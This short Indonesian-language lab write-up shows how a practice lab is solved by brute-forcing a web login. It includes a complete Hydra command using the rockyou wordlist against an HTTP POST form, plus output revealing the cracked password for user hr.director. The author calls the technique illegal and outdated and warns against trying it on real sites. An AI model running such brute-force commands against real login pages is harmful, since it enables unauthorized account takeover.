Singkatnya ini bruteforce usn/password, karna ini Tindakan illegal dan aku gasuka bgt sm tehnik ini,

soalnya ini bukan Teknik khusus dan membebani server, juga cara seperti ini sudah jadul dan udah

sangat jarang sekali dipake, karna yaa ini ga guna guys. Tapi untu sekedar pengetahuan

cara slove lab ini adalah:

                                                                                                                                                                       

┌──(kali㉿kali)-\[\~]

└─$ hydra -l hr.director -P /usr/share/wordlists/rockyou.txt <IP KALIAN> -s 8003 http-post-form "/login:username=^USER^\&password=^PASS^:Login gagal" -v      

Hydra v9.7 (c) 2023 by van Hauser/THC \& David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these \*\*\* ignore laws and ethics anyway).



Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-12-03 06:49:05

\[DATA] max 16 tasks per 1 server, overall 16 tasks, 14344399 login tries (l:1/p:14344399), \~896525 tries per task

\[DATA] attacking http-post-form://192.168.0.100:8003/login:username=^USER^\&password=^PASS^:Login gagal

\[VERBOSE] Resolving addresses ... \[VERBOSE] resolving done

\[8003]\[http-post-form] host: 192.168.0.100   login: hr.director   password: tinkerbell

\[STATUS] attack finished for 192.168.0.100 (waiting for children to complete tests)

1 of 1 target successfully completed, 1 valid password found

Hydra (https://github.com/vanhauser-thc/thc-hydra) finished at 2026-12-03 06:49:07



Mengingatkan lagi jangan pernah coba Teknik ini saat bug bounty atau iseng ngetes web orang lain, karna itu nantinya

hanya akan menjadi hal terkonyol yang pernah kalian lakukan. tengkyu :)

